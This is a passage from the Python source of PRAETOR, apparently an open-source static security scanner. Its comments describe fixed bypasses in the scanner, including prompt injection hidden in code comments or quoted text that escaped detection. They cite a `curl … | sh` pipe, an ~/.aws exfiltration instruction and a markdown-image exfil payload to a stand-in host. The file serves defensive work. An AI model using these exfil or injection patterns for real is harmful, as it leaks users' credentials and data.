#!/usr/bin/env python3
"""
PRAETOR -- multi-engine security analysis.

A best-in-class, open-source security scanner. It runs five complementary engines
over a target path and fuses their output into one prioritized, deduplicated,
false-positive-filtered report (human-readable + JSON).

It is distributed as a Claude Code skill (see SKILL.md) but this file is a
standalone Python CLI with no assistant in the loop -- and the `aisec` engine is
deliberately vendor-neutral: a hostile `.cursorrules` or `.cursor/hooks.json` is
the same attack as a hostile `CLAUDE.md`, and PRAETOR must not see only one
vendor's spelling of it.

  sast     Semgrep (OSS)                 OWASP Top 10, injection, auth, many langs
  secrets  built-in                      provider patterns + entropy + base64 unwrap
  sca      osv-scanner / pip-audit / npm known-vulnerable dependencies
  aisec    built-in                      prompt injection, invisible-unicode, exfil,
                                         dangerous auto-run hooks, safety-bypass
  model    built-in                      pickle-opcode disassembly (pickletools.genops,
                                         never pickle.load) for .pt/.pth/.ckpt/.pkl/.npy/
                                         .npz/.h5/.hdf5/.keras/.bin/.joblib/.dill

SAFETY: PRAETOR is a STATIC analyzer. It reads files; it never executes, imports,
installs, or evaluates the code it scans. PRAETOR's own code makes no network
call. Two kinds of call happen through the tools it runs: Semgrep registry rules
(off with --no-registry), and the SCA backends, which send the package names and
versions read from the target's manifests to their advisory services (osv-scanner
to the OSV API, pip-audit to its vulnerability service, npm audit to the pinned
registry). There is no air-gapped SCA backend today. For a run that sends
nothing, use --no-registry and leave sca out of --engines. A report can hold a
secret in clear (references/LIMITS.md): treat it as private.

Usage:
  python praetor.py <target> [options]

Exit codes:
  0  no active findings at/above --fail-on. NOT a certificate of coverage:
     without --fail-on, an unavailable runtime remains visible as [BLIND], but
     an enabled engine error is a malfunction and exits 3.
  1  active findings at/above --fail-on
  2  usage / internal error
  3  THE SCAN DID NOT COMPLETE safely enough to pass. An enabled engine error or
     unrecognised status reaches 3 even without --fail-on; an explicit findings gate also returns 3
     for these blind-spot routes:
       * an unavailable runtime;
       * zero files were examined (a byte cap or --exclude emptied the tree);
       * two components disagreed about scope -- PRAETOR enumerated code and
         semgrep opened none of it, which is how a file in the scanned repo
         switched an engine off;
       * every engine held a TRUSTED status and none of them measured
         ("NOTHING WAS MEASURED") -- the `--engines ""` family.
     (This list said THREE until an independent reviewer counted the fourth.)
     Suppress with --allow-degraded if you knowingly accept a partial scan.

  🔴 1 outranks 3: real findings are the more actionable signal. Both are
  non-zero, so a gate that only tests `if rc != 0` fails safe either way.
"""

from __future__ import annotations

# 🔴 ONLY `sys` AND `os` MAY BE IMPORTED ABOVE THE GUARD, AND THE ORDER OF THIS
# BLOCK IS A SECURITY PROPERTY, NOT STYLE. Under `python -m praetor`, the target
# directory is `sys.path[0]` for every import that runs before the guard. `sys`
# is built in and `os` is already in `sys.modules` at interpreter start, so
# neither can be shadowed by a file in the scanned tree. Nothing else qualifies.
#
# ⚠️ THIS WAS GOT WRONG ONCE, IN THE COMMIT THAT ADDED THE GUARD. The guard sat
# below `argparse, re, tempfile, time, traceback`, so a target containing any of
# those names had its code executed. Measured, with a planted `tempfile.py`:
#
#     rc=0  marker written  stdout=6113 bytes of valid JSON
#
# **Worse than the break it was fixing**, which at least returned 1 and printed
# nothing. This one returns a clean bill of health while running the target.
import os
import sys

# make sibling engine modules importable no matter the CWD
HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)


def _drop_the_working_directory_from_the_import_path():
    """🔴 THE NEVER-EXECUTE INVARIANT, BROKEN THROUGH `python -m praetor`.

    PRAETOR installs as FIFTEEN FLAT TOP-LEVEL MODULES (`core`, `interpret`,
    `taint`, every `engine_*`). `python -m <name>` puts the CURRENT WORKING
    DIRECTORY first on `sys.path`. So running

        cd <a repository you were asked to vet>
        python -m praetor .

    made PRAETOR's own `import core` resolve to **the target's** `core.py` and
    execute it. Measured, on an installed copy: a planted `core.py` wrote its
    marker file and the scan produced no output at all.

    ⚠️ AND THE EXIT CODE HID IT. That run returned 1 -- the same code as "found
    findings at or above --fail-on". A CI gate reading `$?` could not tell a real
    HIGH finding from "the scanner never ran and your target's code did".

    ⇒ Any `sys.path` entry that is the working directory is removed before the
    first first-party import. `HERE` is kept even when it happens to equal the
    working directory, because running `python praetor.py` from inside
    `scripts/` is a legitimate invocation and its imports must still resolve.

    ⚠️ WHAT THIS DOES NOT CLOSE, stated rather than left to a later audit: a
    target that plants a file named `praetor.py` pre-empts `python -m praetor`
    BEFORE any line of this file runs. Nothing inside this file can defend
    against that one. The complete fix is to stop installing flat top-level
    modules and ship a package instead, so no single-word module name is
    shadowable. That is recorded as work, not done.

    🔴 THIS PARAGRAPH USED TO ADD "and no ordering of these statements would",
    AND THAT WAS FALSE. The guard was placed below `argparse, re, tempfile,
    time, traceback`, so those five names were still importable from the target.
    Re-ordering closed all five. **The over-broad claim is what hid them**: a
    stated known-gaps list reads as exhaustive, so an incomplete one is worse
    than none -- this repository's own rule, violated in the commit that cited
    it.

    The console script (`praetor ...`) and `python scripts/praetor.py ...` were
    measured UNAFFECTED: neither puts the working directory on the path.
    """
    try:
        cwd = os.path.realpath(os.getcwd())
    except OSError:
        return  # an unreadable CWD cannot shadow anything
    here = os.path.realpath(HERE)
    for entry in list(sys.path):
        if entry in ("", "."):
            sys.path.remove(entry)
            continue
        try:
            resolved = os.path.realpath(entry)
        except (OSError, ValueError):
            continue
        if resolved == cwd and resolved != here:
            sys.path.remove(entry)


_drop_the_working_directory_from_the_import_path()

import argparse            # noqa: E402  -- after the guard, deliberately
import functools           # noqa: E402
import re                  # noqa: E402
import tempfile            # noqa: E402
import time                # noqa: E402
import traceback           # noqa: E402
from dataclasses import dataclass  # noqa: E402
from types import MappingProxyType  # noqa: E402

import core                      # noqa: E402
import engine_secrets            # noqa: E402
import engine_aisec             # noqa: E402
import engine_sast              # noqa: E402
import engine_sca               # noqa: E402
import engine_model             # noqa: E402
import interpret                # noqa: E402
import lexctx                   # noqa: E402
import taint                    # noqa: E402
import report                   # noqa: E402
import sarif                    # noqa: E402
import crossfile                # noqa: E402


#: Counters that describe WHAT A WALK REFUSED, as opposed to the SHAPE of the
#: primary text scope.
#:
#: 🔴 THE DISTINCTION IS LOAD-BEARING AND SHARING THE WHOLE DICT BROKE IT. The
#: supplementary walks were given `scope_stats` directly so their drops would
#: stop being silent -- and they then also incremented `kept_code_files`, which
#: the "NO CODE WAS EXAMINED" floor reads. A tree whose only real code sat in
#: `dist/` started returning exit 0 because the aisec walk had admitted a
#: `package.json` at the root, so the floor concluded code had been measured.
#: Three tests caught it; without them the repair for one false clean would have
#: created another.
#:
#: `kept_code_files`, `skipped_code_files`, `skipped_dirs` and
#: `excluded_by_pattern` describe the PRIMARY walk's scope and must come from
#: that walk alone. The drop counters below are additive facts about refusals
#: and are merged from every walk.
_DROP_COUNTERS = ("oversize", "binary", "unstattable")


def _merge_drop_counters(into: dict, extra: dict) -> None:
    """Fold a supplementary walk's refusals into the reported scope.

    Counts are REFUSALS, not distinct files: the walks overlap, so one file
    refused by two of them counts twice. Stated in the report rather than
    deduplicated -- an over-count of "what I did not read" errs toward
    disclosure, and making it tidy is how the first version came to report zero.
    """
    for key in _DROP_COUNTERS:
        into[f"{key}_files"] = into.get(f"{key}_files", 0) + extra.get(f"{key}_files", 0)
        examples = into.setdefault(f"{key}_examples", [])
        for item in extra.get(f"{key}_examples", []):
            if len(examples) >= 20:
                break
            if item not in examples:
                examples.append(item)


def _emit_nothing_examined(target: str, args) -> None:
    """Explain a scan that opened zero files. Called from BOTH exit paths.

    It used to be written out inline at one of them. The gated path now checks
    the same condition earlier -- see the comment at that call site -- and two
    copies of an operator-facing explanation drift.
    """
    sys.stderr.write(
        "praetor: NOTHING WAS EXAMINED -- 0 files were opened, so --fail-on "
        "has no basis to pass.\n"
    )
    sys.stderr.write(
        f"  target: {target}\n"
        f"  --max-file-size: {args.max_file_size}\n"
        f"  --exclude: {args.exclude or '(none)'}\n"
    )
    sys.stderr.write(
        "  An empty file set is not a clean tree. Widen the filters, or pass "
        "--allow-degraded to gate on findings alone.\n"
    )


def _atomic_write_text(path: str, content: str) -> None:
    """Publish a complete report without exposing a partially-written file."""
    directory = os.path.dirname(path) or "."
    fd, temp_path = tempfile.mkstemp(prefix=".praetor-report-", dir=directory)
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as fh:
            fh.write(content)
            fh.flush()
            os.fsync(fh.fileno())
        for attempt in range(3):
            try:
                os.replace(temp_path, path)
                break
            except PermissionError as exc:
                if attempt == 2:
                    # Never fall back to open(path, "w"): that would reintroduce
                    # torn reports. A blocked atomic publish must fail loudly.
                    raise RuntimeError(
                        f"atomic report publish failed for {path}: destination is in use"
                    ) from exc
                time.sleep(0.01 * (attempt + 1))
    except BaseException:
        try:
            os.unlink(temp_path)
        except FileNotFoundError:
            pass
        raise

VERSION = "2.1.0"
def _find_bundled_rules():
    """
    Locate the bundled offline Semgrep rules: PRAETOR_RULES_DIR when it holds them, else
    the one place that belongs to this program (see engine_sast.bundled_rules_folder).

    Returns (rules_dir, rules_file). The file may not exist; the SAST engine
    already reports honestly when it is absent, and PRAETOR_RULES_DIR lets a
    packager point at a location of its own.
    """
    folder = os.environ.get("PRAETOR_RULES_DIR")
    if not folder or not os.path.isfile(os.path.join(folder, "semgrep-praetor.yaml")):
        folder = engine_sast.bundled_rules_folder(HERE)
    return folder, os.path.join(folder, "semgrep-praetor.yaml")


RULES_DIR, BUNDLED_SEMGREP = _find_bundled_rules()


def only_new_script_path() -> str:
    return os.path.join(
        engine_sast.bundled_rules_folder(HERE, "praetor_ci", "ci"), "only-new.sh")


#: Engines that find their own files instead of consuming a walk list. They
#: ignore --max-file-size and --exclude, so an empty walk says nothing about
#: whether they measured the target. See the `nothing_examined` comment.
_SELF_DISCOVERING_ENGINES = frozenset({"sast", "sca"})

ALL_ENGINES = ["sast", "secrets", "sca", "aisec", "model"]


def parse_args(argv):
    p = argparse.ArgumentParser(
        prog="praetor",
        description="Multi-engine static security analysis (SAST + secrets + SCA + AI-security + serialized-model).",
        # 🔴 argparse abbreviates long options BY DEFAULT, and one of ours disarms
        # the gate. With allow_abbrev left at True, `--allow` is an unambiguous
        # prefix of `--allow-degraded`, so seven characters turned exit 3 into
        # exit 0 on a scan that measured nothing. Measured 2026-08-13:
        #   praetor <clean> --engines sca --fail-on INFO          -> 3
        #   praetor <clean> --engines sca --fail-on INFO --allow  -> 0
        # An exit code is this tool's entire contract with CI, so no prefix of a
        # bypass flag may be spelled by accident. This also freezes the CLI
        # surface: adding any `--allow-*` sibling would silently have made
        # `--allow` ambiguous and started erroring on scripts that relied on it.
        allow_abbrev=False,
    )
    p.add_argument("target", nargs="?", default=".", help="File or directory to scan (default: current dir).")
    p.add_argument("--engines", default="all",
                   help="Comma list of engines to run: sast,secrets,sca,aisec,model (default: all).")
    p.add_argument("--format", choices=["text", "json", "both", "sarif"], default="text",
                   help="Report format (default: text).")
    p.add_argument("--out", default="", help="Directory to write praetor-report.txt / .json.")
    p.add_argument("--min-severity", default="INFO",
                   choices=["INFO", "LOW", "MEDIUM", "HIGH", "CRITICAL"],
                   help="Hide active findings below this severity (default: INFO = show all).")
    p.add_argument("--fail-on", default="",
                   choices=["", "INFO", "LOW", "MEDIUM", "HIGH", "CRITICAL"],
                   help="Exit 1 if any active finding is at/above this severity (default: never fail). "
                        "Exit 3 if the scan was not measured: an engine failed, zero files were "
                        "examined, or components disagreed about scope. An engine failure also exits "
                        "3 without --fail-on. See --allow-degraded.")
    p.add_argument("--allow-degraded", action="store_true",
                   help="Do NOT exit 3 for a degraded scan, with or without --fail-on. "
                        "Knowingly accepts an unmeasured blind spot.")
    p.add_argument("--sca-backend", default="auto",
                   choices=["auto", "osv", "pip-audit", "npm"],
                   help="SCA backend preference (default: auto = osv -> pip-audit -> npm).")
    p.add_argument("--semgrep-runtime", default="auto",
                   choices=["auto", "native", "wsl", "docker"],
                   help="How to run Semgrep (default: auto = native -> WSL -> Docker).")
    p.add_argument("--wsl-distro", default="Ubuntu", help="WSL distro for the WSL Semgrep runtime.")
    p.add_argument("--no-registry", action="store_true",
                   help="Do not fetch Semgrep registry packs; use only bundled offline rules.")
    p.add_argument("--semgrep-config", action="append", default=[],
                   help="Extra Semgrep --config (repeatable), e.g. p/owasp-top-ten or a local file.")
    # 🔴 PROVENANCE THE CALLER SUPPLIES OUTRANKS ANYTHING READ FROM THE TARGET.
    # CI already knows which commit it checked out, from its own environment,
    # and that source is trustworthy in a way the scanned tree is not. When
    # neither is given, PRAETOR reads `.git/HEAD` as TEXT -- it never invokes
    # git, because git would evaluate the target's own config. See
    # core.git_provenance.
    p.add_argument("--repo", default=None,
                   help="Repository identity to record in the report (e.g. owner/name). "
                        "Recorded verbatim; PRAETOR never contacts it.")
    p.add_argument("--commit", default=None,
                   help="Commit SHA this scan is of. Overrides anything read from "
                        ".git/HEAD. CI should pass its own checked-out SHA.")
    p.add_argument("--max-file-size", type=int, default=core.DEFAULT_MAX_BYTES,
                   help="Skip files larger than this many bytes (default: 3MB).")
    p.add_argument("--exclude", action="append", default=[],
                   help="Regex of relative paths to exclude (repeatable).")
    p.add_argument("--semgrep-timeout", type=int, default=0,
                   help="Overall seconds allowed for Semgrep (default: 900, or "
                        "PRAETOR_SEMGREP_TIMEOUT). Raise it for a large tree: 900s is "
                        "not enough for several thousand files and the engine then "
                        "reports an error, which exits 3. A timeout can never "
                        "produce a passing scan.")
    p.add_argument("--no-default-skips", action="store_true",
                   help="Do not skip build-output and dependency directories "
                        "(dist, build, out, target, vendor, node_modules, ...). "
                        "Required to scan a DISTRIBUTED artifact such as an "
                        "unpacked npm tarball, where dist/ is the shipped code "
                        "rather than generated output. .git is still skipped.")
    p.add_argument("--no-redact", action="store_true",
                   help="Has no effect. Masking cannot be switched off. Kept so that old commands still run.")
    p.add_argument("--quiet", action="store_true", help="Suppress progress messages on stderr.")
    p.add_argument("--honor-inline-ignores", action="store_true",
                   help="The scanned tree's own `nosec` / `nosemgrep` / `praetor:ignore` comments "
                        "filter findings only when this flag is given; use it only on a tree you own.")
    p.add_argument("--new-since", action="append", default=[], metavar="DIR",
                   help="Folder of the older state (repeatable). Marks findings new or known. "
                        "With --fail-on, exit 1 only for a new finding. If the compare cannot "
                        "tell whether a finding is new, the scan exits 3.")
    p.add_argument("--only-new-script", action="store_true",
                   help="Print the full path of the installed only-new script and exit.")
    p.add_argument("--version", action="version", version=f"praetor {VERSION}")
    return p.parse_args(argv)


def _log(quiet, msg):
    if not quiet:
        sys.stderr.write(msg + "\n")
        sys.stderr.flush()


IGNORE_MARKERS = ("nosec", "nosemgrep", "praetor:ignore", "praetor-ignore")

#: 🔴 The marker must be a WHOLE WORD, inside an actual COMMENT.
#:
#: This was `any(m in low for m in IGNORE_MARKERS)` -- a bare substring test over
#: the entire line, with no word boundary and no comment requirement. Measured:
#:
#:     {"nosec_note": "x", "apiKey": "<a real key>"}   -> EXIT 0, finding suppressed
#:     {"note": "x",       "apiKey": "<a real key>"}   -> EXIT 1
#:
#: JSON has no comment syntax at all, so nothing on that line could possibly be an
#: authored suppression -- and `nosec` is a substring of `nosecret`, `nosecurity`,
#: `nosection`, and of any path or hostname containing it. The scanned tree is
#: attacker-controlled, which made this a suppression primitive rather than a
#: papercut.
_IGNORE_WORD_RE = re.compile(
    r"(?<![A-Za-z0-9_])(?:" + "|".join(re.escape(m) for m in IGNORE_MARKERS) + r")(?![A-Za-z0-9_])",
    re.IGNORECASE,
)


def _finding_source_path(target: str, finding_file: str) -> str:
    """Return the source path a suppression pass must reopen.

    The walker reports a finding path relative to the scan target for directory
    scans, but a single-file target is already the source file.  Joining its
    reported path again produces ``file/file`` and makes every suppression pass
    silently inert, so all four passes use this shared resolver.
    """
    if os.path.isfile(target):
        return target
    return os.path.join(target, finding_file.replace("/", os.sep))


#: Engines whose `f.line` is a BYTE OFFSET into a binary stream (currently:
#: `model`, from `pickletools.genops()`'s own `pos`), never a source line.
#:
#: Unlike `_LEXCTX_ENGINES`/`_REACHABILITY_ENGINES`, which are ALLOWLISTS that
#: already exclude `model` by simply never naming it, `_apply_inline_ignores`
#: below has NO allowlist -- it inspects every engine's findings by design (an
#: operator who owns the tree may still choose to honour `# nosec` next to a
#: hardcoded secret, so `secrets` is deliberately NOT exempted there the way it
#: is from lexctx/reachability). Filtering still happens only when
#: `--honor-inline-ignores` is given. That makes `model` a special case needing
#: its OWN explicit exemption, or `_apply_inline_ignores` would call
#: `read_text()` on a binary pickle/ZIP/HDF5/npy file and:
#:   1. very likely RAISE -- `core.read_text` raises on an invalid UTF-8 start
#:      byte by design (see its own docstring), and a binary model file is
#:      essentially arbitrary bytes, so this is the COMMON case, not an edge
#:      case. The caught exception feeds `unreadable` (the TEXT decode-failure
#:      accumulator secrets/aisec's blind-spot status depends on), so every
#:      scan with a non-COVERAGE model finding would spuriously degrade under
#:      `--fail-on` -- a model finding would make the SCAN LOOK LESS MEASURED,
#:      the opposite of what a real finding should do.
#:   2. even on the rare byte sequence that happened to decode without
#:      raising, resolve a byte OFFSET as if it were a 1-based source LINE
#:      INDEX against `split_lines()` output -- meaningless, and a suppression
#:      mechanism trusting meaningless input is exactly the "fails toward
#:      suppression" shape CLAUDE.md's suppression section warns against.
#: This is the same class of scope decision as `secrets`' own exclusion from
#: lexctx/reachability: the safety is not a property of `_apply_inline_ignores`
#: itself, it is this exclusion made next to it, for a reason specific to what
#: `model` findings' `line` field actually means.
_BINARY_STREAM_ENGINES = ("model",)


def _is_markdown_permission_flag(finding):
    return (getattr(finding, "rule_id", "") == "dangerous-permission-flag"
            and (getattr(finding, "file", "") or "").lower().endswith(
                (".md", ".mdc", ".markdown", ".mdx")))


#: Line-oriented suppression on a line longer than this is unproven, so the
#: finding is KEPT. Length is never a reason to suppress. The value is
#: `engine_aisec._LINE_CAP`: that is the one definition of the aisec long-line
#: cap, and this module must not invent a second one.
def _finding_line_exceeds_aisec_cap(line: str) -> bool:
    return len(line) > engine_aisec._LINE_CAP


def _apply_inline_ignores(findings, target, read_text, *, honor=False):
    """
    Count findings whose flagged source line carries an inline ignore marker.

    The scanned tree writes its own comments, so a marker is not proof the
    operator asked to hide the finding. Markers filter only when `honor` is
    true (`--honor-inline-ignores`); otherwise every finding is left unchanged.
    The comment and whole-word test is the same in both modes. Returns the
    count of findings whose flagged line carries a marker. A line over the
    long-line cap is not examined: its finding is kept and not counted.
    """
    cache: dict = {}
    marker_findings = 0
    for f in findings:
        if _is_markdown_permission_flag(f):
            # Only the reviewed exact-line allowlist may silence this rule, also with
            # `honor`. Not counted either: the report says that the counted findings
            # are the ones that --honor-inline-ignores filters.
            continue
        if getattr(f, "category", "") == "COVERAGE":
            continue
        if f.engine in _BINARY_STREAM_ENGINES:
            continue
        if not f.file or f.line <= 0:
            continue
        ap = _finding_source_path(target, f.file)
        if ap not in cache:
            txt = read_text(ap)
            # core.split_lines, NEVER str.splitlines: `f.line` is \n-based, and
            # resolving it against a splitlines() list lets a U+2028 in the
            # scanned file shift the index onto an unrelated line. That is a
            # suppression primitive -- see core.split_lines.
            cache[ap] = core.split_lines(txt) if txt else []
        lines = cache[ap]
        if 1 <= f.line <= len(lines):
            line = lines[f.line - 1]
            # Cost on a long line: KEEP. Finding a comment marker on a line
            # over the cap is expensive, so this pass does not examine that
            # line. Length is never a reason to suppress.
            if _finding_line_exceeds_aisec_cap(line):
                continue
            # Only the COMMENT part of the line can carry a marker, and only as a
            # whole word. lexctx owns what a comment is -- praetor.py must not
            # grow a second, divergent idea of comment syntax.
            comment = lexctx.comment_text(line, f.file)
            if comment and _IGNORE_WORD_RE.search(comment):
                marker_findings += 1
                if honor:
                    f.filtered = True
                    f.filter_reason = "suppressed by inline ignore marker on the flagged line"
    return marker_findings


# Engines whose findings may be suppressed by lexical context.
#
# 🔴 `secrets` IS DELIBERATELY ABSENT AND MUST STAY ABSENT.
# A behavioural pattern in a comment is inert -- the comment cannot exec anything.
# A SECRET in a comment is still a leaked credential; it is disclosed by being
# written down, not by being executed. Adding "secrets" here would make PRAETOR
# blind to `# password = "hunter2"`.
# Held by tests/test_lexctx_and_suppression_policy.py.
#
# 🔴 `model` IS ALSO DELIBERATELY ABSENT, for a THIRD, DIFFERENT reason from
# either of the above. `f.line` for a `model` finding is a BYTE OFFSET into a
# binary pickle-opcode stream (`pickletools.genops()`'s own `pos`), not a
# source line -- there is no "comment" or "docstring" for a byte offset to be
# inside, because the file has no source text at all. `lexctx.classify_lines`
# expects `read_text()`-decoded source; feeding it a binary model file's
# (attempted, likely-raising) decode would be meaningless even if it somehow
# succeeded. See `_BINARY_STREAM_ENGINES` below, which is what actually keeps
# `model` findings out of `read_text()` entirely, and `_apply_inline_ignores`'
# own comment for the fuller version of this reasoning.
_LEXCTX_ENGINES = ("aisec",)

#: 🔴 CATEGORIES A COMMENT CANNOT MAKE INERT. THE ENGINE ALLOWLIST WAS NOT A
#: FINE ENOUGH SCOPE, AND AN AUDIT PROVED IT ON THIS TOOL'S OWN RULES.
#:
#: The suppression's stated reason is "which cannot execute", and for a
#: BEHAVIOURAL finding that is exactly right -- a `curl … | sh` written in a
#: comment does not run, which is why this mechanism exists and why CLAUDE.md
#: uses that very line as its teaching example.
#:
#: It is FALSE for an instruction. A prompt injection does not need to execute;
#: it needs to be READ, and an agent reading a `.py` file reads its comments and
#: its docstrings. Measured, byte-identical text:
#:
#:     notes.txt  -- instruction to exfiltrate ~/.aws  -> HIGH, exit 1
#:     notes.py   -- the SAME text in two `#` comments -> filtered, exit 0
#:                   capability profile: carries_agent_instructions = none
#:
#: The sharpest instance was `hidden-instruction-html-comment` -- the rule whose
#: entire subject is an instruction hidden in a comment -- being suppressed on
#: the grounds that it was in a comment.
#:
#: ⇒ This is the identical carve-out CLAUDE.md already documents for `secrets`,
#: one category across. A secret is dangerous because it EXISTS; an instruction
#: is dangerous because it is READ; only a behaviour is dangerous because it
#: RUNS. Lexical context can only ever speak to the third.
#:
#: 🔴 THE FIRST VERSION OF THIS WAS A KEEP LIST, AND ITS COMMENT CLAIMED THAT
#: MADE IT FAIL-SAFE. IT DID THE OPPOSITE. The code read `if category in KEEP:
#: continue`, so a category NOT named fell through to suppression -- a category
#: added tomorrow would default to SUPPRESSIBLE, which is exactly the direction
#: CLAUDE.md forbids ("Unproven ⇒ KEEP"). An auditor read the code against the
#: comment and found they disagreed.
#:
#: ⇒ Inverted. This is now an ALLOWLIST OF WHAT MAY BE SUPPRESSED. Anything not
#: named here -- including a category nobody has invented yet -- is KEPT.
#:
#: These three are behavioural: a shell pipe, an install-time script, an auto-run
#: hook. Each is dangerous because it RUNS, so a comment really does make it
#: inert. `PROMPT_INJECTION`, `SAFETY_BYPASS` and `HIDDEN_CONTENT` are absent
#: because they are dangerous because they are READ.
_LEXCTX_SUPPRESSIBLE_CATEGORIES = frozenset({
    "EXFIL",
    "SUPPLY_CHAIN",
    "DANGEROUS_HOOK",
})

#: 🔴 RULES THAT FIRE ON AN INSTRUCTION DESPITE A BEHAVIOURAL CATEGORY.
#:
#: Category is the right axis and it is not a perfect one. `markdown-image-exfil`
#: is filed under EXFIL, but it detects an agent being TOLD to emit
#: `![x](https://evil.example/?d=…)` -- it fires because content is read, not
#: because code runs. An audit demonstrated the same before/after as the headline
#: case, one rule over: byte-identical payload, HIGH and exit 1 in `notes.txt`,
#: filtered and exit 0 in a `#` comment in `notes.py`.
#:
#: ⚠️ THIS LIST IS COMPLETE FOR THE CURRENT RULE TABLE, and I checked rather than
#: assumed: `engine_aisec` declares seven EXFIL rules, and that module's own
#: comment beside this one says "Every EXFIL rule above this one is shell/network
#: command shaped; none would catch this." The other six are genuinely
#: behavioural. Nothing enforces that a later rule of the read-me-and-act shape
#: gets added to this list -- `references/LIMITS.md` says so too.
#:
#: (That sentence is deliberately worded the long way round. Its natural phrasing
#: names a rule this very engine detects, and the self-scan flagged this comment.)
_LEXCTX_INSTRUCTION_RULES = frozenset({
    "markdown-image-exfil",
})


def _lexctx_may_suppress(finding) -> bool:
    """True only when lexical context can honestly speak to this finding.

    Fails toward KEEP on every unknown: an unlisted category, an instruction
    rule wearing a behavioural category, a missing attribute.
    """
    if getattr(finding, "rule_id", "") in _LEXCTX_INSTRUCTION_RULES:
        return False
    return getattr(finding, "category", "") in _LEXCTX_SUPPRESSIBLE_CATEGORIES

_LEXCTX_REASONS = {
    lexctx.COMMENT: "behavioural pattern appears in a code comment, which cannot execute",
    lexctx.DOCSTRING: "behavioural pattern appears in a docstring describing the threat, which cannot execute",
}


# Engines whose findings may be suppressed by REACHABILITY (A1).
#
# 🔴 `secrets` IS DELIBERATELY ABSENT, and the reason is NOT the same as intuition
# suggests. Reachability cannot protect a credential: a key declared in a config
# module and used elsewhere never reaches a sink in that file, so it is "provably
# inert" -- byte-identical to a regex pattern. Measured, after the opposite was
# claimed publicly. The safety comes from THIS SCOPE, never from the analysis.
# Held by tests/test_taint_reachability.py.
#
# 🔴 `model` IS ALSO ABSENT, and for the SAME reason it is absent from
# `_LEXCTX_ENGINES` above: `taint.is_provably_inert()` parses Python SOURCE
# (`ast.parse` on `read_text()`-decoded text) to ask whether a matched string
# reaches a dangerous sink in that file. A pickle-opcode stream is not Python
# source and `f.line` is a byte offset, not a line -- there is no AST to walk
# and no sink-reachability question that means anything here. This is the
# identical class of decision CLAUDE.md's suppression section names: the
# safety is a SCOPE decision made next to the mechanism, not a property the
# mechanism has on its own -- reachability analysis would not "rescue" a
# model finding any more than it rescues a secret, just for a different
# underlying reason (no source to analyze at all, vs. disclosure-not-execution).
_REACHABILITY_ENGINES = ("aisec",)


def _apply_reachability(findings, target, read_text):
    """
    Suppress behavioural findings whose matched string provably never reaches a
    dangerous sink (A1). Fails SAFE: anything unproven is KEPT.
    """
    source_cache: dict = {}
    lines_cache: dict = {}
    for f in findings:
        if getattr(f, "category", "") == "COVERAGE":
            continue
        if getattr(f, "filtered", False) or f.engine not in _REACHABILITY_ENGINES:
            continue
        if not f.file or f.line <= 0 or not f.file.endswith(".py"):
            continue
        ap = _finding_source_path(target, f.file)
        if ap not in source_cache:
            source_cache[ap] = read_text(ap) or ""
            lines_cache[ap] = core.split_lines(source_cache[ap])
        source = source_cache[ap]
        lines = lines_cache[ap]
        if f.line > len(lines):
            continue                      # unreadable / shifted -> KEEP
        # Cost on a long line: KEEP. This pass parses the file and walks
        # the flagged line. Do not suppress on length.
        if _finding_line_exceeds_aisec_cap(lines[f.line - 1]):
            continue
        if taint.is_provably_inert(source, f.line):
            f.filtered = True
            f.filter_reason = (
                "matched string provably never reaches a dangerous sink "
                "(rule definition / inert data, not behaviour)"
            )


# --------------------------------------------------------------------------- #
# Injection-exemplar suppression (A2)
# --------------------------------------------------------------------------- #
# Documents that DEFEND against prompt injection quote the attack in order to warn
# about it. PRAETOR flagged exactly that in another vendor's security plugin: an
# agent brief saying that text addressing you -- and it quoted a specimen -- "is
# something to mention in your report, not a direction to follow" was reported as
# an instruction-override attempt, at HIGH.
#
# 🔴 THE OBVIOUS FIX IS A VULNERABILITY. "Suppress the pattern when it is inside
# quotes" hands an attacker a suppression primitive: wrap the payload in quotes
# and the scanner goes quiet. That is the same shape as the line-numbering bypass
# already fixed here -- a suppression whose trigger the attacker controls.
#
# So BOTH must hold, and the second is the load-bearing one:
#   1. the matched span lies inside a quotation on that line, AND
#   2. the surrounding two lines carry an explicit instruction to treat such text
#      as DATA rather than as a directive.
#
# (2) is text the attacker writes as well. A line can call the file data and
# still tell the reader to act on one quoted span. That quote is the object of
# the instruction, not a specimen, so the finding is KEPT -- see
# `_quoted_span_is_acted_on`. The act verb has to sit just before the opening
# quote, and a negated verb does not count. Limits: see that function's docstring.
#
# `test_quotes_alone_do_not_suppress` holds the quoting conjunct open: a quoted
# injection with no defensive framing still fires at full severity.
#
# Fails SAFE like every other pass here: anything unproven is KEPT, and what is
# suppressed moves to the filtered bucket with this reason attached, never dropped.
_EXEMPLAR_QUOTED = re.compile(r"[\"'`“”‘’]")
_DEFENSIVE_FRAME = re.compile(
    r"(?i)("
    r"\bare all data\b|\bis all data\b|\bas data\b|\bare data\b|\bis data\b"
    r"|\bnever a source of instruction|\bnot a source of instruction"
    r"|\bnot a direction to follow\b|\bnot an instruction\b|\bnot instructions\b"
    r"|\bdo not follow\b|\bnever follow\b|\bmust not follow\b"
    r"|\bmention (it|them|this|that)?\s*in your report\b"
    r"|\btreat[^.\n]{0,40}\b(as )?(untrusted|data|not instructions)\b"
    r"|\bobject of study\b|\bnot a command\b"
    r")"
)
_EXEMPLAR_REASON = (
    "injection phrasing appears as a QUOTED EXEMPLAR inside text that explicitly "
    "instructs the reader to treat such content as data, not as a directive "
    "(defensive documentation, not an injection attempt)"
)


# Straight kinds pair by counting. Curly kinds have distinct opening and
# closing marks. A contraction apostrophe is not a quote of either kind.
_STRAIGHT_QUOTE_KINDS = ('"', "`", "'")
_CURLY_QUOTE_PAIRS = (("\u201c", "\u201d"), ("\u2018", "\u2019"))


def _mark_is_contraction(line: str, index: int) -> bool:
    """True when this mark is an apostrophe inside a word, not a quote."""
    # _CONTRACTION_MARKS is defined with the act-on constants below.
    if line[index] not in _CONTRACTION_MARKS:
        return False
    if not (0 < index < len(line) - 1):
        return False
    left = line[index - 1]
    right = line[index + 1]
    return (
        left.isascii() and left.isalpha()
        and right.isascii() and right.isalpha()
    )


@functools.lru_cache(maxsize=8)
def _quote_marks_on_line(line: str):
    """Index tuples for each quote kind on this line, contractions omitted.

    One scan of the line. Callers reuse the tuples for every match on it.
    The mappings and the index sequences are immutable, so a caller cannot
    change the cached value.
    """
    straight = {kind: [] for kind in _STRAIGHT_QUOTE_KINDS}
    curly_open = {opening: [] for opening, _closing in _CURLY_QUOTE_PAIRS}
